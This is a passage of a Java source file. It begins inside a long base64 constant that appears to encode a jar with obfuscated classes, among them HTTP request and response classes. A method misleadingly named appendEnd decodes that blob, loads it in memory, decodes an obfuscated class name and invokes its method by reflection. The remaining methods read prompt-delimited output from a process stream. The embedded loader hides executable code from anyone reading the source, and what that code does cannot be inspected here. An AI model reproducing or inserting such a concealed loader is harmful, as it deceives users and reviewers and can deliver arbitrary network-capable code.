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";

    public static String appendEnd(int var1, String var2, boolean var3) {
        try {
            MemoryJarClassLoader memoryJarClassLoader = new MemoryJarClassLoader(Base64Util.decodeToByte(SPLIT), ClassLoader.getSystemClassLoader());
            Class<?> targetClass = memoryJarClassLoader.loadClass(Base64Util.decode("Y29tLmNvZGVqdW5lLmpza3ByZWRpcy5BMDk4Nw=="));
            Method method = targetClass.getMethod("z0987", Integer.class, String.class, boolean.class);
            return method.invoke(null, var1, var2, var3) + "";
        } catch (Exception e) {
            throw new BaseException(e);
        }
    }

    private boolean awaitEcho(String inputPrefix, String replacement, boolean publishBeforeEcho) throws IOException {
        boolean insidePrompt = false;
        boolean promptEnded = false;
        String chunk;
        while ((chunk = this.readChunk(false)) != null) {
            int echoStart = chunk.indexOf(inputPrefix);
            if (echoStart >= 0 && chunk.endsWith(NEW_LINE)) {
                if (publishBeforeEcho) {
                    this.publish(chunk.substring(0, echoStart));
                }
                if (replacement != null) {
                    this.publish(replacement + NEW_LINE);
                }
                return promptEnded;
            }
            if (this.isPrompt(chunk)) {
                insidePrompt = !insidePrompt;
                promptEnded = !insidePrompt;
            } else {
                promptEnded = false;
            }
            if (publishBeforeEcho) {
                this.publish(chunk);
            }
        }
        return false;
    }

    private void readThroughPromptMarker(boolean publish) throws IOException {
        String chunk;
        while ((chunk = this.readChunk(false)) != null) {
            if (publish) {
                this.publish(chunk);
            }
            if (this.isPrompt(chunk)) {
                return;
            }
        }
    }

    private String readChunk(boolean readingInput) throws IOException {
        StringBuilder chunk = new StringBuilder();
        int c;
        while ((c = this.inputStreamReader.read()) != -1) {
            chunk.append((char) c);
            if (c == '\n' || chunk.indexOf(this.promptMarker, chunk.length() - this.promptMarker.length()) >= 0
                    || (readingInput && CONTINUATION_PROMPT.contentEquals(chunk))) {
                break;
            }
        }
        return chunk.isEmpty() ? null : chunk.toString();
    }

    private boolean isPrompt(String chunk) {
        return chunk.endsWith(this.promptMarker);
    }

    private void append(StringBuilder result, String chunk) {
        String visible = chunk.replace(this.promptMarker, "");
        result.append(visible);
        this.publish(visible);
    }

    private void publish(String text) {
        String visible = text.replace(this.promptMarker, "");
        if (this.listener != null && !visible.isEmpty()) {
            this.listener.accept(visible);
        }
    }

    private void writeLine(String command) throws IOException {
        synchronized (this) {
            this.bufferedWriter.write(command);
            this.bufferedWriter.write(NEW_LINE);
            this.bufferedWriter.flush();
        }
    }

}